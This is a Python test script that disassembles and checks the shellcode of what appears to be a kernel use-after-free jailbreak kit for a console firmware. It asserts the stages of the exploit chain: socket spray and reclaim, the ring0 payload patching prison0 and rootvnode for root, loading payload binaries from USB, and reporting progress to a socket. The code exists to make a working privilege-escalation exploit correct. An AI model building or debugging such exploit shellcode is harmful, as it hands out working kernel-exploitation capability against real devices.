#!/usr/bin/env python3
"""verify_shellcode.py -- disassemble every shellcode this kit builds and
check encoding + semantic invariants. Run: python3 verify_shellcode.py"""
import sys, struct
sys.path.insert(0, ".")
from capstone import Cs, CS_ARCH_X86, CS_MODE_64
from shellcode_1302 import diag_shellcode, final_shellcode, build_ring0_body
from offsets_1302 import SPRAY_BASE_DEFAULT, K_PRISON0, K_ROOTVNODE

md = Cs(CS_ARCH_X86, CS_MODE_64)
errors = []

def check(name, cond, detail=""):
    print(("PASS  " if cond else "FAIL  ") + name + ("   " + detail if detail else ""))
    if not cond: errors.append(name)

def disasm_all(code, base=0):
    return [(i.address, i.mnemonic, i.op_str, i.bytes.hex())
            for i in md.disasm(code, base)]

def has_imm64_string(code, s: bytes):
    """True if s was embedded as mov rax, imm64 chunks (how the builders do it)."""
    for i in range(0, len(s), 8):
        chunk = int.from_bytes(s[i:i+8].ljust(8, b"\x00"), "little")
        if b"\x48\xb8" + struct.pack("<Q", chunk) not in code:
            return False
    return True

ip, port, base = "192.168.1.50", 9091, SPRAY_BASE_DEFAULT

# ================= diag =================
diag = diag_shellcode(ip, port, base)
insns = disasm_all(diag)
covered = sum(len(i[3]) // 2 for i in insns)
check("diag: full decode", covered == len(diag), f"{len(diag)} bytes")
check("diag: MP132 magic present", struct.pack("<Q", 0x3332504d31303332) in diag)
check("diag: spray base present", struct.pack("<Q", base) in diag)
check("diag: 0x1337 present", struct.pack("<Q", 0x1337) in diag)
check("diag: sockaddr correct",
      bytes([16, 2]) + struct.pack(">H", 9091) + bytes([192, 168, 1, 50]) in diag)
check("diag: mmap(477)", b"\x48\xb8" + struct.pack("<Q", 477) + b"\x0f\x05" in diag)
check("diag: socket(97)", b"\x48\xb8" + struct.pack("<Q", 97) + b"\x0f\x05" in diag)
check("diag: connect(98)", b"\x48\xb8" + struct.pack("<Q", 98) + b"\x0f\x05" in diag)
check("diag: write(4)", b"\x48\xb8" + struct.pack("<Q", 4) + b"\x0f\x05" in diag)
check("diag: thr_exit(431)", b"\x48\xb8" + struct.pack("<Q", 431) + b"\x0f\x05" in diag)
check("diag: fits blob (<= 0xe00)", len(diag) <= 0xE00, f"{len(diag)} bytes")

# ================= ring0 body =================
body, wp_off = build_ring0_body()
ri = disasm_all(body)
check("ring0: full decode", sum(len(i[3]) // 2 for i in ri) == len(body), f"{len(body)} bytes")
rtext = "\n".join(f"{m} {o}" for _, m, o, _ in ri)
check("ring0: rdmsr present", "rdmsr" in rtext)
check("ring0: ELF magic compare", "0x464c457f" in rtext)
check("ring0: gs:[0] thread read", "qword ptr gs:[0]" in rtext)
check("ring0: k_prison0 deref", hex(K_PRISON0)[2:] in rtext)
check("ring0: k_rootvnode deref", hex(K_ROOTVNODE)[2:] in rtext)
check("ring0: magic store", "0x3052474e" in rtext)
check("ring0: workptr movabs at off 11", body[9:11] == b"\x49\xbd" and wp_off == 11)
check("ring0: ret at end", body[-1:] == b"\xc3")
starts = {a for a, _, _, _ in ri}
jmpback_addr = None
for a, m, o, _ in ri:
    if m == "jmp" and o.startswith("0x"):
        tgt = int(o, 16)
        check(f"ring0: jmp@{a:#x} -> {tgt:#x} lands on insn", tgt in starts)
        jmpback_addr = a
je_elf = [(a, o) for a, m, o, _ in ri if m in ("je", "jz") and int(o, 16) > 0x30 and int(o, 16) < 0x50]
check("ring0: ELF-found je skips the back-jump",
      bool(je_elf) and int(je_elf[0][1], 16) > jmpback_addr,
      f"je->{je_elf[0][1] if je_elf else '?'} backjmp@{jmpback_addr:#x}")

# ================= final =================
fin = final_shellcode(ip, port)
check("final: fits blob budget (<= 0x1c00)", len(fin) <= 0x1c00, f"{len(fin)} bytes")
marks = [b"S1: workbuf ok\n", b"S2: buffers armed\n",
         b"S2b: kpatch.bin loaded from usb\n", b"S3: dynlib list ok\n",
         b"S4: uaf trigger starting\n", b"S4a: apm clones held\n",
         b"S4b: cpu pin attempted\n", b"S4c: 126 udp sockets open\n",
         b"S4d: hole freed + reclaim sprayed\n", b"S4e: trigger fired, survived\n",
         b"S5: no ring0 magic - uaf did not fire\n",
         b"S5: RING0 MAGIC SEEN - kernel code exec!\n",
         b"S6: still not root\n", b"S6: uid 0 - jailbreak landed\n",
         b"S7: hen.bin read, calling entry\n",
         b"S8: hen returned - check the console screen\n"]
for s in marks:
    check(f"final: {s[:13].decode()!r} embedded", has_imm64_string(fin, s))
for p in (b"/dev/apm\x00", b"/mnt/usb0/kpatch.bin\x00", b"/mnt/usb0/hen.bin\x00"):
    check(f"final: path {p[:18]!r} embedded", has_imm64_string(fin, p))

# decode every code region between embedded data blobs (sockaddr + strings):
# data blobs are exactly the imm64 chunks + sockaddr; easier: the sockaddr is
# the only non-imm64 data. Find it:
sa = bytes([16, 2]) + struct.pack(">H", 9091) + bytes([192, 168, 1, 50]) + bytes(8)
idx = fin.find(sa)
check("final: sockaddr present exactly once", idx >= 0 and fin.find(sa, idx + 1) < 0)
# decode from 0 to sockaddr, and from after sockaddr to end, verifying full decode
ok_regions = True
pos = 0
spans = []
if idx >= 0:
    spans = [(0, idx), (idx + 16, len(fin))]
else:
    spans = [(0, len(fin))]
for s, e in spans:
    seg = fin[s:e]
    segs = disasm_all(seg, s)
    cov = sum(len(i[3]) // 2 for i in segs)
    if cov != len(seg):
        ok_regions = False
        print(f"    region {s:#x}-{e:#x}: decoded {cov}/{len(seg)} -- desync at "
              + (f"{segs[-1][0]:#x}" if segs else "?"))
check("final: code decodes fully around embedded data", ok_regions)

# every short jump in the decoded regions must land on an instruction start
bad_j = []
for s, e in spans:
    seg = fin[s:e]
    segs = disasm_all(seg, s)
    st = {a for a, _, _, _ in segs}
    for a, m, o, _ in segs:
        if m in ("je", "jne", "jz", "jl", "jle", "jmp") and o.startswith("0x"):
            if int(o, 16) not in st:
                bad_j.append((a, m, o))
check("final: all short jumps land on instructions", not bad_j, str(bad_j[:5]))

# semantic checks for the bugs this verifier has already caught once:
check("final: no stray 'jmp +2' (fall-through bug)", b"\xeb\x02" not in fin)
check("final: kpatch-load jle skips whole store", b"\x7e\x11" in fin)
check("final: hen-entry jne skips whole block", b"\x75\x0b" in fin)

# near-jump semantics in S5/S6: the je-near target must be the first
# instruction of the yes-report, and the jmp-near target must be the first
# instruction AFTER the yes-report.
def find_near_pair(code, no_msg, yes_msg, after_sysnum):
    """Returns (ok, detail): verifies 'je NEAR yes; no-report; jmp NEAR end;
    yes-report' structure exactly."""
    no_first = int.from_bytes(no_msg[:8].ljust(8, b"\x00"), "little")
    yes_first = int.from_bytes(yes_msg[:8].ljust(8, b"\x00"), "little")
    no_mov = b"\x48\xb8" + struct.pack("<Q", no_first)
    yes_mov = b"\x48\xb8" + struct.pack("<Q", yes_first)
    p_no = code.find(no_mov)
    p_yes = code.find(yes_mov)
    if p_no < 0 or p_yes < 0:
        return False, "messages not found"
    # instruction immediately before no-report must be je-near (0f 84 rel32)
    je_at = p_no - 6
    if code[je_at:je_at + 2] != b"\x0f\x84":
        return False, f"no je-near before no-report (at {je_at:#x}: {code[je_at:je_at+2].hex()})"
    je_rel = struct.unpack("<i", code[je_at + 2:je_at + 6])[0]
    if je_at + 6 + je_rel != p_yes:
        return False, f"je-near target {je_at+6+je_rel:#x} != yes-report {p_yes:#x}"
    # the no-report block ends with 'movabs rax,4; syscall' then e9 rel32
    tail = b"\x48\xb8" + struct.pack("<Q", 4) + b"\x0f\x05\xe9"
    p_tail = code.find(tail, p_no)
    if p_tail < 0 or p_tail > p_yes:
        return False, "jmp-near not found after no-report"
    jmp_at = p_tail + len(tail) - 1          # the e9 is tail's last byte
    jmp_rel = struct.unpack("<i", code[jmp_at + 1:jmp_at + 5])[0]
    # yes-report block ends with 'movabs rax,4; syscall'
    p_yes_end = code.find(b"\x48\xb8" + struct.pack("<Q", 4) + b"\x0f\x05", p_yes)
    expected_end = p_yes_end + 12
    if jmp_at + 5 + jmp_rel != expected_end:
        return False, f"jmp-near target {jmp_at+5+jmp_rel:#x} != end {expected_end:#x}"
    # and the instruction after yes-report must be movabs rax, after_sysnum
    if after_sysnum is not None:
        want = b"\x48\xb8" + struct.pack("<Q", after_sysnum)
        if code[expected_end:expected_end + len(want)] != want:
            return False, f"after yes-report: {code[expected_end:expected_end+10].hex()} != sysnum({after_sysnum})"
    return True, f"je@{je_at:#x}->yes@{p_yes:#x}, jmp@{jmp_at:#x}->end@{expected_end:#x}"

ok, det = find_near_pair(fin, b"S5: no ring0 magic - uaf did not fire\n",
                         b"S5: RING0 MAGIC SEEN - kernel code exec!\n", 24)
check("final: S5 near-jump structure exact", ok, det)
ok, det = find_near_pair(fin, b"S6: still not root\n",
                         b"S6: uid 0 - jailbreak landed\n", None)
# after S6's yes-report comes S7's hen-path open: 'mov rdi, r12' (4c 89 e7)
p_s6yes = fin.find(b"\x48\xb8" + struct.pack("<Q",
                  int.from_bytes(b"S6: uid 0 - jailbreak landed\n"[:8], "little")))
if ok:
    j = fin.find(b"\x48\xb8" + struct.pack("<Q", 4) + b"\x0f\x05", p_s6yes)
    ok = fin[j + 12:j + 15] == b"\x4c\x89\xe7"
    det += f", followed by hen open setup: {fin[j+12:j+15].hex()}"
check("final: S6 near-jump structure exact", ok, det)

# every jmp/je/jne (short or near) target must be an instruction start
segs_all = []
for s, e in spans:
    segs_all += disasm_all(fin[s:e], s)
starts_all = {a for a, _, _, _ in segs_all}
bad_t = []
for a, m, o, _ in segs_all:
    if m in ("jmp", "je", "jne", "jz", "jl", "jle") and o.startswith("0x"):
        if int(o, 16) not in starts_all:
            bad_t.append((a, m, o))
check("final: every jump target is an instruction start", not bad_t, str(bad_t[:6]))
# the S7 'jne +11' target must be the 'call r15' (41 ff d7) address
idx_jne = fin.find(b"\x75\x0b")
if idx_jne >= 0:
    tgt = idx_jne + 2 + 0x0b
    check("final: jne+11 lands on call r15", fin[tgt:tgt+3] == b"\x41\xff\xd7",
          f"at {tgt:#x}: {fin[tgt:tgt+3].hex()}")
else:
    check("final: jne+11 present", False)

# semantic spot checks on the final shellcode
ft = "\n".join(f"{m} {o}" for _, m, o, _ in disasm_all(fin, 0))
check("final: mmap(477) used", "0x1dd" in ft)
check("final: socket(97) used", "0x61" in ft)
check("final: connect(98) used", "0x62" in ft)
check("final: setsockopt(105) used", "0x69" in ft)
check("final: ioctl(54) used", "0x36" in ft)
check("final: getuid(24) used", "0x18" in ft)
check("final: open(5) used", "0x5" in ft)

# OPERAND-level checks: the SIB-indexed instructions must use r14 as index,
# not rsi (the REX.X bug this verifier caught once). Capstone prints the
# operands, so we assert on its rendering.
segs2 = []
for s, e in spans:
    segs2 += disasm_all(fin[s:e], s)
op_texts = [f"{m} {o}" for _, m, o, _ in segs2]
from shellcode_1302 import WORK_APMFDS, WORK_SOCKFDS
apm_stores = [t for t in op_texts if "r12 + r14*4" in t and hex(WORK_APMFDS) in t]
sock_stores = [t for t in op_texts if "r12 + r14*4" in t and hex(WORK_SOCKFDS) in t]
rsi_indexed = [t for t in op_texts if "r12 + rsi*4" in t]
check("final: apm fd stores indexed by r14", len(apm_stores) == 1, str(apm_stores))
check("final: sock fd stores/loads indexed by r14", len(sock_stores) == 2, str(sock_stores))
check("final: no rsi-indexed SIB left", not rsi_indexed, str(rsi_indexed))
# sanity: the three fd-array loops compare r14 against their bounds
loop_cmps = [t for t in op_texts if t.startswith("cmp r14, ")]
check("final: loop bound compares present", len(loop_cmps) == 3, str(loop_cmps))

# the hen entry computation must be 'add r15, rbx' (the REX.R bug decoded as
# 'add r15, r11' once)
add_rbx = [t for t in op_texts if t == "add r15, rbx"]
add_r11 = [t for t in op_texts if t == "add r15, r11"]
check("final: 'add r15, rbx' (not r11) in hen entry", len(add_rbx) == 1 and not add_r11,
      f"rbx={len(add_rbx)} r11={len(add_r11)}")

# work buffer layout must not overlap (the hen-path-vs-msgbuf bug this
# verifier caught once): check the constants directly.
from shellcode_1302 import (WORK_STRS, WORK_MSGBUF, WORK_APMFDS, WORK_SOCKFDS,
                            WORK_RING0, WORK_KPATCHBUF, WORK_HENBUF, WORK_IOBUF,
                            WORK_SPRAY, WORK_FAKEOPS)
hen_end = WORK_STRS + 0x30 + len(b"/mnt/usb0/hen.bin\x00")
check("layout: hen path ends before msgbuf", hen_end <= WORK_MSGBUF,
      f"hen_end={hen_end:#x} msgbuf={WORK_MSGBUF:#x}")
check("layout: msgbuf (128B) ends before apm fds", WORK_MSGBUF + 128 <= WORK_APMFDS)
check("layout: apm fds (80B) end before sock fds", WORK_APMFDS + 80 <= WORK_SOCKFDS)
check("layout: sock fds (504B) end before ring0", WORK_SOCKFDS + 504 <= WORK_RING0)
check("layout: ring0 (277B) ends before kpatchbuf", WORK_RING0 + 277 <= WORK_KPATCHBUF)
check("layout: kpatchbuf (314B) ends before henbuf", WORK_KPATCHBUF + 314 <= WORK_HENBUF)
check("layout: spray (104B) and fakeops don't collide",
      WORK_SPRAY + 104 <= WORK_FAKEOPS and WORK_FAKEOPS + 0x20 <= WORK_STRS)

print()
print("RESULT:", "ALL CHECKS PASSED" if not errors else f"{len(errors)} FAILURES: {errors}")
sys.exit(1 if errors else 0)
